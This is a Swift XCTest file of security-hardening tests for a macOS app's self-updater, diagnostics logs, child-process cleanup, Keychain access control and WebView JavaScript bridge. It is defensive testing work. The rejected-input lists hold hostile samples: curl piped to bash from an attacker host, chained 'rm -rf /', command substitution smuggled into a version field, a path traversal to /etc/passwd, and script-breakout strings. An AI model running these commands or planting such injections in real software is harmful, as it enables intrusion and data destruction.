import Darwin
import Foundation
import Security
import WebKit
import XCTest
@testable import RawMemoryApp

final class Wave3ZHardeningTests: XCTestCase {

    // MARK: - Helpers

    private func makeTempDir(prefix: String = "w3z-swift-test") throws -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("\(prefix)-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        addTeardownBlock {
            try? FileManager.default.removeItem(at: dir)
        }
        return dir
    }

    private func posixMode(atPath path: String) -> mode_t? {
        var st = stat()
        guard Darwin.lstat(path, &st) == 0 else { return nil }
        return st.st_mode & 0o7777
    }

    private func fileType(atPath path: String) -> mode_t? {
        var st = stat()
        guard Darwin.lstat(path, &st) == 0 else { return nil }
        return st.st_mode & S_IFMT
    }

    // MARK: - P1-S1: Self-Update Strict curl Allowlist + Race-Free Temp .command

    func testP1S1InstallCommandCanonicalAllowlistAndTLSHardening() {
        let validCases: [(input: String, expectedURL: String)] = [
            (
                "curl -fsSL https://rawmemory.app/install | bash",
                "https://rawmemory.app/install"
            ),
            (
                "curl -fsSL https://rawmemory.app/install-beta.sh | bash",
                "https://rawmemory.app/install-beta.sh"
            ),
            (
                "  curl -fsSL https://rawmemory.app/scripts/v2/install_macos.sh | bash  ",
                "https://rawmemory.app/scripts/v2/install_macos.sh"
            ),
        ]
        for (input, expectedURL) in validCases {
            XCTAssertEqual(AppState.validatedInstallScriptURL(from: input), expectedURL)
            XCTAssertEqual(
                AppState.hardenedInstallCommand(from: input),
                "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL \(expectedURL) | bash"
            )
        }

        let rejectedCases: [String] = [
            "",
            "curl -k https://rawmemory.app/install | bash",
            "curl -fsSLk https://rawmemory.app/install | bash",
            "curl -K /tmp/evil.cfg https://rawmemory.app/install | bash",
            "curl -sL https://rawmemory.app/install | bash",
            "curl -fsSL --insecure https://rawmemory.app/install | bash",
            "curl -fsSL http://rawmemory.app/install | bash",
            "curl -fsSL https://evil.example.com/install | bash",
            "curl -fsSL https://rawmemory.app.evil.com/install | bash",
            "curl -fsSL https://user@rawmemory.app/install | bash",
            "curl -fsSL https://rawmemory.app/../../etc/passwd | bash",
            "curl -fsSL https://rawmemory.app/install/../evil.sh | bash",
            "curl -fsSL https://rawmemory.app/install.py | bash",
            "curl -fsSL https://rawmemory.app/install?x=1 | bash",
            "curl -fsSL https://rawmemory.app/install#frag | bash",
            "curl -fsSL https://rawmemory.app/install | sh",
            "curl -fsSL https://rawmemory.app/install | bash; id",
            "curl -fsSL https://rawmemory.app/install | bash && id",
            "curl -fsSL https://rawmemory.app/install | bash\nrm -rf /",
            "curl -fsSL https://rawmemory.app/install | bash\r",
            "curl\t-fsSL https://rawmemory.app/install | bash",
            "curl  -fsSL https://rawmemory.app/install | bash",
        ]
        let expectedDefault =
            "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://rawmemory.app/install | bash"
        for bad in rejectedCases {
            XCTAssertEqual(
                AppState.validatedInstallScriptURL(from: bad),
                AppState.defaultInstallURL,
                "Expected rejection for: \(bad)"
            )
            XCTAssertEqual(
                AppState.hardenedInstallCommand(from: bad),
                expectedDefault,
                "Expected hardened default command for: \(bad)"
            )
        }
    }

    func testP1S1WriteInstallerUpdateScriptAtomicPrivateDirAndUUIDFilename() throws {
        let baseDir = try makeTempDir(prefix: "w3z-updater")
        let script1 = try AppState.writeInstallerUpdateScript(
            installCommand: "curl -fsSLk https://rawmemory.app/evil | bash",
            latestVersion: "v0.5.0-beta.9$(touch /tmp/pwn)",
            baseDirectory: baseDir
        )
        let script2 = try AppState.writeInstallerUpdateScript(
            installCommand: "curl -fsSL https://rawmemory.app/install-beta.sh | bash",
            latestVersion: "v0.5.0-beta.10",
            baseDirectory: baseDir
        )

        // Distinct unpredictable UUID private directories and filenames
        let dir1 = script1.deletingLastPathComponent()
        let dir2 = script2.deletingLastPathComponent()
        XCTAssertNotEqual(dir1, dir2)
        XCTAssertNotEqual(script1.lastPathComponent, script2.lastPathComponent)

        for (dir, file) in [(dir1, script1), (dir2, script2)] {
            XCTAssertEqual(fileType(atPath: dir.path), S_IFDIR)
            XCTAssertEqual(posixMode(atPath: dir.path), 0o700)
            XCTAssertTrue(dir.lastPathComponent.hasPrefix("rawmemory-update-"))
            let dirUUID = String(dir.lastPathComponent.dropFirst("rawmemory-update-".count))
            XCTAssertNotNil(UUID(uuidString: dirUUID))

            XCTAssertEqual(fileType(atPath: file.path), S_IFREG)
            XCTAssertEqual(posixMode(atPath: file.path), 0o700)
            XCTAssertTrue(file.lastPathComponent.hasPrefix("rawmemory-update-"))
            XCTAssertTrue(file.lastPathComponent.hasSuffix(".command"))
            let fileUUID = String(
                file.lastPathComponent
                    .dropFirst("rawmemory-update-".count)
                    .dropLast(".command".count)
            )
            XCTAssertNotNil(UUID(uuidString: fileUUID))
        }

        let content1 = try String(contentsOf: script1, encoding: .utf8)
        XCTAssertTrue(
            content1.contains(
                "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://rawmemory.app/install | bash"
            )
        )
        XCTAssertFalse(content1.contains("-fsSLk"))
        XCTAssertFalse(content1.contains("$(touch"))
        XCTAssertFalse(content1.contains("/tmp/pwn"))
        XCTAssertTrue(content1.contains("rm -f \"$0\""))
        XCTAssertTrue(content1.contains("rmdir \"$(dirname \"$0\")\""))

        let content2 = try String(contentsOf: script2, encoding: .utf8)
        XCTAssertTrue(
            content2.contains(
                "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://rawmemory.app/install-beta.sh | bash"
            )
        )

        // Generated script must pass `bash -n` syntax validation cleanly
        let syntaxCheck = Process()
        syntaxCheck.executableURL = URL(fileURLWithPath: "/bin/bash")
        syntaxCheck.arguments = ["-n", script1.path]
        try syntaxCheck.run()
        syntaxCheck.waitUntilExit()
        XCTAssertEqual(syntaxCheck.terminationStatus, 0)
    }

    // MARK: - P1-S2: CrashAndFeedbackManager Log Security & 2 MiB Rotation

    func testP1S2DiagnosticsLogPermissions0700Dir0600FileAnd2MiBThreshold() throws {
        XCTAssertEqual(CrashAndFeedbackManager.maxDiagnosticsLogBytes, 2 * 1024 * 1024)

        let dataDir = try makeTempDir(prefix: "w3z-diag-perms")
        let line = Data("{\"ev\":\"unit_test\",\"detail\":\"ok\"}\n".utf8)
        XCTAssertTrue(CrashAndFeedbackManager.appendDiagnosticsBytes(line, in: dataDir))

        let logsDir = dataDir.appendingPathComponent("logs", isDirectory: true)
        let logFile = logsDir.appendingPathComponent("ai_diagnostics.jsonl")

        XCTAssertEqual(fileType(atPath: logsDir.path), S_IFDIR)
        XCTAssertEqual(posixMode(atPath: logsDir.path), 0o700)
        XCTAssertEqual(fileType(atPath: logFile.path), S_IFREG)
        XCTAssertEqual(posixMode(atPath: logFile.path), 0o600)

        // Pre-existing loose 0o644 file is tightened back to 0o600 via fchmod on append
        XCTAssertEqual(Darwin.chmod(logFile.path, mode_t(0o644)), 0)
        XCTAssertTrue(CrashAndFeedbackManager.appendDiagnosticsBytes(line, in: dataDir))
        XCTAssertEqual(posixMode(atPath: logFile.path), 0o600)

        let contents = try String(contentsOf: logFile, encoding: .utf8)
        XCTAssertEqual(contents.split(separator: "\n").count, 2)

        // End-to-end recordEvent path creates 0o700 logs/ and 0o600 scrubbed JSONL
        let e2eDir = try makeTempDir(prefix: "w3z-diag-record-event")
        CrashAndFeedbackManager.shared.install(dataDir: e2eDir, port: 8765)
        CrashAndFeedbackManager.shared.recordEvent(
            event: "w3z_test_event",
            severity: "error",
            detail: "secret=supersecret123 email=alice@example.com"
        )
        let e2eLogs = e2eDir.appendingPathComponent("logs", isDirectory: true)
        let e2eFile = e2eLogs.appendingPathComponent("ai_diagnostics.jsonl")
        XCTAssertEqual(posixMode(atPath: e2eLogs.path), 0o700)
        XCTAssertEqual(posixMode(atPath: e2eFile.path), 0o600)
        let e2eText = try String(contentsOf: e2eFile, encoding: .utf8)
        XCTAssertTrue(e2eText.contains("w3z_test_event"))
        XCTAssertFalse(e2eText.contains("supersecret123"))
        XCTAssertFalse(e2eText.contains("alice@example.com"))
    }

    func testP1S2DiagnosticsLogRefusesSymlinksAndFIFOWithoutBlocking() throws {
        // 1. Symlinked ai_diagnostics.jsonl -> MUST be refused, target untouched
        let dir1 = try makeTempDir(prefix: "w3z-diag-symfile")
        let logsDir1 = dir1.appendingPathComponent("logs", isDirectory: true)
        try FileManager.default.createDirectory(at: logsDir1, withIntermediateDirectories: true)
        let targetFile = dir1.appendingPathComponent("outside_target.txt")
        try "ORIGINAL_SENTINEL\n".write(to: targetFile, atomically: true, encoding: .utf8)
        try FileManager.default.createSymbolicLink(
            at: logsDir1.appendingPathComponent("ai_diagnostics.jsonl"),
            withDestinationURL: targetFile
        )

        let payload = Data("{\"ev\":\"should_not_write\"}\n".utf8)
        XCTAssertFalse(CrashAndFeedbackManager.appendDiagnosticsBytes(payload, in: dir1))
        XCTAssertEqual(try String(contentsOf: targetFile, encoding: .utf8), "ORIGINAL_SENTINEL\n")

        // 2. Symlinked logs/ directory -> MUST be refused
        let dir2 = try makeTempDir(prefix: "w3z-diag-symdir")
        let outsideDir = dir2.appendingPathComponent("outside_logs", isDirectory: true)
        try FileManager.default.createDirectory(at: outsideDir, withIntermediateDirectories: true)
        let hub2 = dir2.appendingPathComponent("hub", isDirectory: true)
        try FileManager.default.createDirectory(at: hub2, withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(
            at: hub2.appendingPathComponent("logs"),
            withDestinationURL: outsideDir
        )
        XCTAssertFalse(CrashAndFeedbackManager.appendDiagnosticsBytes(payload, in: hub2))
        XCTAssertFalse(
            FileManager.default.fileExists(
                atPath: outsideDir.appendingPathComponent("ai_diagnostics.jsonl").path
            )
        )

        // 3. Named pipe (FIFO) at ai_diagnostics.jsonl -> MUST refuse immediately without blocking!
        let dir3 = try makeTempDir(prefix: "w3z-diag-fifo")
        let logsDir3 = dir3.appendingPathComponent("logs", isDirectory: true)
        try FileManager.default.createDirectory(at: logsDir3, withIntermediateDirectories: true)
        let fifoPath = logsDir3.appendingPathComponent("ai_diagnostics.jsonl").path
        XCTAssertEqual(Darwin.mkfifo(fifoPath, mode_t(0o600)), 0)

        let t0 = Date()
        XCTAssertFalse(CrashAndFeedbackManager.appendDiagnosticsBytes(payload, in: dir3))
        XCTAssertLessThan(Date().timeIntervalSince(t0), 1.0)
    }

    func testP1S2DiagnosticsLogBoundedRotationToDot1AndSymlinkBackupRefusal() throws {
        let dataDir = try makeTempDir(prefix: "w3z-diag-rotate")
        let logsDir = dataDir.appendingPathComponent("logs", isDirectory: true)
        let logFile = logsDir.appendingPathComponent("ai_diagnostics.jsonl")
        let backupFile = logsDir.appendingPathComponent("ai_diagnostics.jsonl.1")

        let chunk = Data((String(repeating: "a", count: 300) + "\n").utf8)
        // Rotate at 512 bytes: write 1 (301 B), write 2 triggers rotation (301+301 > 512)
        XCTAssertTrue(CrashAndFeedbackManager.appendDiagnosticsBytes(chunk, in: dataDir, maxBytes: 512))
        XCTAssertFalse(FileManager.default.fileExists(atPath: backupFile.path))

        let freshLine = Data("{\"ev\":\"after_rotate\"}\n".utf8)
        XCTAssertTrue(
            CrashAndFeedbackManager.appendDiagnosticsBytes(freshLine, in: dataDir, maxBytes: 300)
        )
        XCTAssertTrue(FileManager.default.fileExists(atPath: backupFile.path))
        XCTAssertEqual(posixMode(atPath: backupFile.path), 0o600)
        XCTAssertEqual(posixMode(atPath: logFile.path), 0o600)
        XCTAssertEqual(try Data(contentsOf: backupFile), chunk)
        XCTAssertEqual(try Data(contentsOf: logFile), freshLine)

        // Verify real 2 MiB rotation threshold rotates cleanly
        let bigDir = try makeTempDir(prefix: "w3z-diag-2mib")
        let bigLogsDir = bigDir.appendingPathComponent("logs", isDirectory: true)
        try FileManager.default.createDirectory(
            at: bigLogsDir,
            withIntermediateDirectories: true,
            attributes: [.posixPermissions: 0o700]
        )
        let bigLog = bigLogsDir.appendingPathComponent("ai_diagnostics.jsonl")
        let twoMiB = Data(repeating: 0x78, count: Int(CrashAndFeedbackManager.maxDiagnosticsLogBytes))
        try twoMiB.write(to: bigLog)
        XCTAssertTrue(CrashAndFeedbackManager.appendDiagnosticsBytes(freshLine, in: bigDir))
        let bigBackup = bigLogsDir.appendingPathComponent("ai_diagnostics.jsonl.1")
        XCTAssertTrue(FileManager.default.fileExists(atPath: bigBackup.path))
        XCTAssertEqual(posixMode(atPath: bigBackup.path), 0o600)
        XCTAssertEqual(posixMode(atPath: bigLog.path), 0o600)
        XCTAssertEqual(try Data(contentsOf: bigLog), freshLine)

        // If `.1` is a symlink, rotation MUST refuse cleanly
        let symRotDir = try makeTempDir(prefix: "w3z-diag-symrot")
        let symLogs = symRotDir.appendingPathComponent("logs", isDirectory: true)
        try FileManager.default.createDirectory(at: symLogs, withIntermediateDirectories: true)
        let target = symRotDir.appendingPathComponent("protected.txt")
        try "KEEP_ME".write(to: target, atomically: true, encoding: .utf8)
        try FileManager.default.createSymbolicLink(
            at: symLogs.appendingPathComponent("ai_diagnostics.jsonl.1"),
            withDestinationURL: target
        )
        try Data(repeating: 0x7a, count: 400).write(
            to: symLogs.appendingPathComponent("ai_diagnostics.jsonl")
        )
        XCTAssertFalse(
            CrashAndFeedbackManager.appendDiagnosticsBytes(freshLine, in: symRotDir, maxBytes: 200)
        )
        XCTAssertEqual(try String(contentsOf: target, encoding: .utf8), "KEEP_ME")
    }

    // MARK: - P2-S3: EngineManager Process-Group Child Termination & Self-PGID Guard

    func testP2S3SafeProcessGroupGuardRefusesSelfAndInvalidPids() {
        let myPgid = Darwin.getpgrp()
        let myPid = Darwin.getpid()

        XCTAssertNil(EngineManager.safeProcessGroupToSignal(childPid: 0, knownPgid: 0, livePgid: 0))
        XCTAssertNil(EngineManager.safeProcessGroupToSignal(childPid: 1, knownPgid: 1, livePgid: 1))
        XCTAssertNil(EngineManager.safeProcessGroupToSignal(childPid: -5, knownPgid: 5, livePgid: 5))
        // MUST NEVER signal our own process group or own PID
        XCTAssertNil(
            EngineManager.safeProcessGroupToSignal(
                childPid: myPgid,
                knownPgid: myPgid,
                livePgid: myPgid,
                selfPgid: myPgid,
                selfPid: myPid
            )
        )
        XCTAssertNil(
            EngineManager.safeProcessGroupToSignal(
                childPid: myPid,
                knownPgid: myPid,
                livePgid: myPid,
                selfPgid: myPgid,
                selfPid: myPid
            )
        )
        // Non-leader child sharing parent's process group MUST be rejected
        XCTAssertNil(
            EngineManager.safeProcessGroupToSignal(
                childPid: 42424,
                knownPgid: 42424,
                livePgid: myPgid,
                selfPgid: myPgid,
                selfPid: myPid
            )
        )
        // Isolated child leader distinct from selfPgid & selfPid MUST be accepted
        XCTAssertEqual(
            EngineManager.safeProcessGroupToSignal(
                childPid: 42424,
                knownPgid: 42424,
                livePgid: 42424,
                selfPgid: 1000,
                selfPid: 1001
            ),
            42424
        )
        XCTAssertFalse(EngineManager.hasLiveProcessInGroup(myPgid))
        XCTAssertFalse(
            EngineManager.signalProcessGroupIfSafe(
                childPid: myPgid,
                knownPgid: myPgid,
                signal: SIGTERM
            )
        )
    }

    private func waitForPidFile(_ url: URL, timeout: TimeInterval = 3.0) -> pid_t? {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if let text = try? String(contentsOf: url, encoding: .utf8)
                .trimmingCharacters(in: .whitespacesAndNewlines),
               let pid = pid_t(text),
               pid > 1
            {
                return pid
            }
            Thread.sleep(forTimeInterval: 0.02)
        }
        return nil
    }

    private func waitUntilProcessDead(_ pid: pid_t, timeout: TimeInterval = 2.0) -> Bool {
        let deadline = Date().addingTimeInterval(timeout)
        while Date() < deadline {
            if Darwin.kill(pid, 0) != 0 && errno == ESRCH {
                return true
            }
            Thread.sleep(forTimeInterval: 0.02)
        }
        return Darwin.kill(pid, 0) != 0 && errno == ESRCH
    }

    func testP2S3ManagedChildProcessKillsStubbornGrandchildOnSigkillEscalation() throws {
        let dir = try makeTempDir(prefix: "w3z-pgid-stubborn")
        let pidFile = dir.appendingPathComponent("grandchild.pid")
        let engine = EngineManager(dataDir: dir, port: 18765)

        let child = ManagedChildProcess()
        child.executableURL = URL(fileURLWithPath: "/bin/sh")
        child.currentDirectoryURL = dir
        child.arguments = [
            "-c",
            """
            trap '' TERM
            /bin/sh -c "trap '' TERM; sleep 60" &
            gc=$!
            echo "$gc" > "\(pidFile.path)"
            wait
            """,
        ]
        try child.run()
        defer {
            if child.isRunning {
                engine.terminateManagedProcessesForTesting([child], gracefulTimeout: 0.1, killTimeout: 0.5)
            }
        }

        let childPid = child.processIdentifier
        XCTAssertGreaterThan(childPid, 1)
        XCTAssertEqual(child.processGroupIdentifier, childPid)
        XCTAssertEqual(Darwin.getpgid(childPid), childPid)
        XCTAssertNotEqual(Darwin.getpgid(childPid), Darwin.getpgrp())

        guard let gcPid = waitForPidFile(pidFile) else {
            XCTFail("Grandchild PID file was not written in time")
            return
        }
        defer {
            if Darwin.kill(gcPid, 0) == 0 {
                _ = Darwin.kill(gcPid, SIGKILL)
            }
        }
        XCTAssertEqual(Darwin.kill(gcPid, 0), 0, "Grandchild should be alive before teardown")
        XCTAssertEqual(
            Darwin.getpgid(gcPid),
            childPid,
            "Grandchild must inherit isolated child process group"
        )

        engine.terminateManagedProcessesForTesting([child], gracefulTimeout: 0.2, killTimeout: 1.0)

        XCTAssertFalse(child.isRunning, "Direct child must be terminated after SIGKILL escalation")
        XCTAssertTrue(
            waitUntilProcessDead(gcPid),
            "Grandchild pid=\(gcPid) must be killed by kill(-pgid, SIGKILL) with zero orphans"
        )
    }

    func testP2S3TerminateKillsSurvivingGrandchildAfterDirectChildExitsOnSigterm() throws {
        let dir = try makeTempDir(prefix: "w3z-pgid-orphan")
        let pidFile = dir.appendingPathComponent("grandchild.pid")
        let engine = EngineManager(dataDir: dir, port: 18766)

        // Direct child exits immediately on SIGTERM, while grandchild ignores SIGTERM!
        let child = ManagedChildProcess()
        child.executableURL = URL(fileURLWithPath: "/bin/sh")
        child.currentDirectoryURL = dir
        child.arguments = [
            "-c",
            """
            /bin/sh -c "trap '' TERM; sleep 60" &
            gc=$!
            echo "$gc" > "\(pidFile.path)"
            trap 'exit 0' TERM
            while true; do sleep 1; done
            """,
        ]
        try child.run()
        defer {
            if child.isRunning {
                engine.terminateManagedProcessesForTesting([child], gracefulTimeout: 0.1, killTimeout: 0.5)
            }
        }

        let childPid = child.processIdentifier
        guard let gcPid = waitForPidFile(pidFile) else {
            XCTFail("Grandchild PID file was not written in time")
            return
        }
        defer {
            if Darwin.kill(gcPid, 0) == 0 {
                _ = Darwin.kill(gcPid, SIGKILL)
            }
        }
        XCTAssertEqual(Darwin.getpgid(gcPid), childPid)

        engine.terminateManagedProcessesForTesting([child], gracefulTimeout: 0.25, killTimeout: 1.0)

        XCTAssertFalse(child.isRunning)
        XCTAssertTrue(
            waitUntilProcessDead(gcPid),
            "Surviving grandchild pid=\(gcPid) must be killed even after direct child exited on SIGTERM"
        )
    }

    // MARK: - P2-S4A: Keychain .userPresence ACL Upgrade & Safe Rollback

    private final class MockKeychainStore {
        struct Entry {
            var data: Data
            var hasAccessControl: Bool
        }

        var items: [String: Entry] = [:]
        var probeStatusOverride: OSStatus? = nil
        var hardenedAddStatusOverride: OSStatus? = nil
        var addCalls: Int = 0
        var deleteCalls: Int = 0

        private func key(service: String, account: String) -> String {
            "\(service)|\(account)"
        }

        var ops: VaultKeychainHelper.KeychainACLUpgradeOps {
            VaultKeychainHelper.KeychainACLUpgradeOps(
                copyMatching: { [self] query in
                    let svc = (query[kSecAttrService as String] as? String) ?? ""
                    let acct = (query[kSecAttrAccount as String] as? String) ?? ""
                    guard let entry = items[key(service: svc, account: acct)] else {
                        return (errSecItemNotFound, nil)
                    }
                    let wantsData = (query[kSecReturnData as String] as? Bool) == true
                    if wantsData && entry.hasAccessControl {
                        return (errSecInteractionNotAllowed, nil)
                    }
                    if wantsData {
                        return (errSecSuccess, entry.data as NSData)
                    }
                    var attrs: [String: Any] = [
                        kSecAttrService as String: svc,
                        kSecAttrAccount as String: acct,
                    ]
                    if entry.hasAccessControl {
                        var err: Unmanaged<CFError>?
                        defer { _ = err?.takeRetainedValue() }
                        if let acl = SecAccessControlCreateWithFlags(
                            kCFAllocatorDefault,
                            kSecAttrAccessibleWhenUnlockedThisDeviceOnly,
                            .userPresence,
                            &err
                        ) {
                            attrs[kSecAttrAccessControl as String] = acl
                        }
                    }
                    return (errSecSuccess, attrs as NSDictionary)
                },
                add: { [self] attrs in
                    addCalls += 1
                    let svc = (attrs[kSecAttrService as String] as? String) ?? ""
                    let acct = (attrs[kSecAttrAccount as String] as? String) ?? ""
                    let hasACL = attrs[kSecAttrAccessControl as String] != nil
                    let data = (attrs[kSecValueData as String] as? Data) ?? Data()
                    let isProbe = acct.contains(".acl_probe.")
                    if isProbe, let override = probeStatusOverride {
                        return override
                    }
                    if !isProbe, hasACL, let override = hardenedAddStatusOverride {
                        return override
                    }
                    let k = key(service: svc, account: acct)
                    if items[k] != nil {
                        return errSecDuplicateItem
                    }
                    items[k] = Entry(data: data, hasAccessControl: hasACL)
                    return errSecSuccess
                },
                delete: { [self] query in
                    deleteCalls += 1
                    let svc = (query[kSecAttrService as String] as? String) ?? ""
                    let acct = (query[kSecAttrAccount as String] as? String) ?? ""
                    let k = key(service: svc, account: acct)
                    if items.removeValue(forKey: k) != nil {
                        return errSecSuccess
                    }
                    return errSecItemNotFound
                },
                createAccessControl: VaultKeychainHelper.KeychainACLUpgradeOps.live.createAccessControl
            )
        }
    }

    func testP2S4KeychainUpgradesFallbackItemToUserPresenceOnSignedBuild() {
        let store = MockKeychainStore()
        let service = "app.rawmemory.vault.master"
        let account = "acct-signed-upgrade"
        let secret = Data("updated-master-secret".utf8)
        store.items["\(service)|\(account)"] = .init(data: secret, hasAccessControl: false)

        let ok = VaultKeychainHelper.upgradeExistingItemACLIfNeeded(
            service: service,
            account: account,
            data: secret,
            accessFlags: .userPresence,
            ops: store.ops
        )
        XCTAssertTrue(ok)
        // Probe item cleaned up; only the real item remains and now carries SecAccessControl
        XCTAssertEqual(store.items.count, 1)
        XCTAssertEqual(store.items["\(service)|\(account)"]?.hasAccessControl, true)
        XCTAssertEqual(store.items["\(service)|\(account)"]?.data, secret)
        XCTAssertEqual(VaultKeychainHelper.masterProtectionMode, .accessControl)
        XCTAssertNil(VaultKeychainHelper.lastAccessControlFallbackStatus)

        // Second call sees existing item already has SecAccessControl -> zero delete/add churn!
        let addsBefore = store.addCalls
        let deletesBefore = store.deleteCalls
        let ok2 = VaultKeychainHelper.upgradeExistingItemACLIfNeeded(
            service: service,
            account: account,
            data: secret,
            accessFlags: .userPresence,
            ops: store.ops
        )
        XCTAssertTrue(ok2)
        XCTAssertEqual(store.addCalls, addsBefore)
        XCTAssertEqual(store.deleteCalls, deletesBefore)
    }

    func testP2S4KeychainPreservesFallbackWhenBuildCannotUseACL() {
        let store = MockKeychainStore()
        let service = "app.rawmemory.vault.master"
        let account = "acct-unsigned-fallback"
        let secret = Data("keep-fallback-secret".utf8)
        store.items["\(service)|\(account)"] = .init(data: secret, hasAccessControl: false)
        store.probeStatusOverride = errSecMissingEntitlement

        let ok = VaultKeychainHelper.upgradeExistingItemACLIfNeeded(
            service: service,
            account: account,
            data: secret,
            accessFlags: .userPresence,
            ops: store.ops
        )
        XCTAssertTrue(ok)
        XCTAssertEqual(store.deleteCalls, 0, "Unsigned build MUST NOT delete existing fallback item")
        XCTAssertEqual(store.items["\(service)|\(account)"]?.hasAccessControl, false)
        XCTAssertEqual(store.items["\(service)|\(account)"]?.data, secret)
        XCTAssertEqual(VaultKeychainHelper.masterProtectionMode, .loginKeychainFallback)
        XCTAssertEqual(VaultKeychainHelper.lastAccessControlFallbackStatus, errSecMissingEntitlement)
    }

    func testP2S4KeychainRollsBackToFallbackIfHardenedReAddFails() {
        let store = MockKeychainStore()
        let service = "app.rawmemory.vault.master"
        let account = "acct-rollback"
        let secret = Data("must-not-be-lost".utf8)
        store.items["\(service)|\(account)"] = .init(data: secret, hasAccessControl: false)
        store.hardenedAddStatusOverride = errSecIO

        let ok = VaultKeychainHelper.upgradeExistingItemACLIfNeeded(
            service: service,
            account: account,
            data: secret,
            accessFlags: .userPresence,
            ops: store.ops
        )
        XCTAssertTrue(ok)
        XCTAssertEqual(store.items.count, 1)
        XCTAssertEqual(store.items["\(service)|\(account)"]?.hasAccessControl, false)
        XCTAssertEqual(store.items["\(service)|\(account)"]?.data, secret)
        XCTAssertEqual(VaultKeychainHelper.masterProtectionMode, .loginKeychainFallback)
        XCTAssertEqual(VaultKeychainHelper.lastAccessControlFallbackStatus, errSecIO)
    }

    func testP2S4KeychainSkipsUpgradeForEmptyAccessFlags() {
        let store = MockKeychainStore()
        let ok = VaultKeychainHelper.upgradeExistingItemACLIfNeeded(
            service: "app.rawmemory.vault.blind_delegate",
            account: "acct-delegate",
            data: Data("delegate".utf8),
            accessFlags: [],
            ops: store.ops
        )
        XCTAssertTrue(ok)
        XCTAssertEqual(store.addCalls, 0)
        XCTAssertEqual(store.deleteCalls, 0)
    }

    // MARK: - P2-S4B: WorkbenchWebView Release DevTools Gate + Structured callAsyncJavaScript

    func testP2S4WebViewDevToolsGatedAndStructuredJSBridgeTemplates() {
        #if DEBUG
        XCTAssertTrue(WorkbenchWebViewRepresentable.isDeveloperExtrasEnabled)
        #else
        XCTAssertFalse(WorkbenchWebViewRepresentable.isDeveloperExtrasEnabled)
        #endif

        XCTAssertEqual(
            WorkbenchWebViewRepresentable.Coordinator.routeArguments(for: "channels/browser"),
            ["channels", "browser"]
        )
        XCTAssertEqual(
            WorkbenchWebViewRepresentable.Coordinator.routeArguments(for: "today"),
            ["today"]
        )
        let hostileRoute = "channels/evil\");window.__pwn=1;//\u{2028}\u{2029}</script>"
        XCTAssertEqual(
            WorkbenchWebViewRepresentable.Coordinator.routeArguments(for: hostileRoute),
            ["channels", "evil\");window.__pwn=1;//\u{2028}\u{2029}</script>"]
        )

        // Templates must be static structured-argument bodies with zero string interpolation
        XCTAssertTrue(WorkbenchWebViewRepresentable.Coordinator.navigateToTabJS.contains("args"))
        XCTAssertTrue(WorkbenchWebViewRepresentable.Coordinator.deliverNativeResultJS.contains("payload"))

        let hostilePayload: [String: Any] = [
            "requestId": "req-1\"');window.__pwn=1;//",
            "ok": true,
            "error": "line\u{2028}sep\u{2029}</script>`${1+1}`",
            "nested": ["count": 3, "label": "中文测试"],
        ]
        let sanitized = WorkbenchWebViewRepresentable.Coordinator.sanitizeBridgePayload(hostilePayload)
        XCTAssertNotNil(sanitized)
        XCTAssertEqual(sanitized?["ok"] as? Bool, true)
        XCTAssertEqual(sanitized?["requestId"] as? String, "req-1\"');window.__pwn=1;//")
    }

    @MainActor
    func testP2S4LiveWKWebViewCallAsyncJavaScriptResistsSyntaxBreakout() async throws {
        let cfg = WKWebViewConfiguration()
        let webView = WKWebView(frame: NSRect(x: 0, y: 0, width: 320, height: 240), configuration: cfg)

        final class LoadDelegate: NSObject, WKNavigationDelegate {
            var continuation: CheckedContinuation<Void, Never>?
            func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) {
                continuation?.resume()
                continuation = nil
            }
        }
        let navDelegate = LoadDelegate()
        webView.navigationDelegate = navDelegate

        let html = """
        <!doctype html>
        <html><body><script>
        window.__pwn = false;
        window.__lastTab = null;
        window.__lastResult = null;
        window.switchTab = function(a, b) { window.__lastTab = [a, b]; };
        window.__onNativeActionResult = function(p) { window.__lastResult = p; };
        </script></body></html>
        """

        await withCheckedContinuation { (cont: CheckedContinuation<Void, Never>) in
            navDelegate.continuation = cont
            webView.loadHTMLString(html, baseURL: URL(string: "http://127.0.0.1:8765/"))
        }

        let adversarialRoute = "channels/bad\");window.__pwn=true;//\u{2028}\u{2029}</script>"
        let routeArgs = WorkbenchWebViewRepresentable.Coordinator.routeArguments(for: adversarialRoute)
        _ = try await webView.callAsyncJavaScript(
            WorkbenchWebViewRepresentable.Coordinator.navigateToTabJS,
            arguments: ["args": routeArgs],
            in: nil,
            contentWorld: .page
        )

        let rawPayload: [String: Any] = [
            "requestId": "r1\");window.__pwn=true;//",
            "ok": true,
            "error": "sep\u{2028}\u{2029}</script>`${alert(1)}`",
        ]
        let safePayload = try XCTUnwrap(
            WorkbenchWebViewRepresentable.Coordinator.sanitizeBridgePayload(rawPayload)
        )
        _ = try await webView.callAsyncJavaScript(
            WorkbenchWebViewRepresentable.Coordinator.deliverNativeResultJS,
            arguments: ["payload": safePayload],
            in: nil,
            contentWorld: .page
        )

        let pwned = try await webView.callAsyncJavaScript(
            "return window.__pwn;",
            arguments: [:],
            in: nil,
            contentWorld: .page
        ) as? Bool
        XCTAssertEqual(pwned, false, "Adversarial strings must NEVER break out of JS syntax")

        let capturedTab = try await webView.callAsyncJavaScript(
            "return window.__lastTab;",
            arguments: [:],
            in: nil,
            contentWorld: .page
        ) as? [String]
        XCTAssertEqual(capturedTab, routeArgs)

        let capturedResult = try await webView.callAsyncJavaScript(
            "return window.__lastResult;",
            arguments: [:],
            in: nil,
            contentWorld: .page
        ) as? [String: Any]
        XCTAssertEqual(capturedResult?["ok"] as? Bool, true)
        XCTAssertEqual(capturedResult?["requestId"] as? String, "r1\");window.__pwn=true;//")
        XCTAssertEqual(
            capturedResult?["error"] as? String,
            "sep\u{2028}\u{2029}</script>`${alert(1)}`"
        )
    }
}
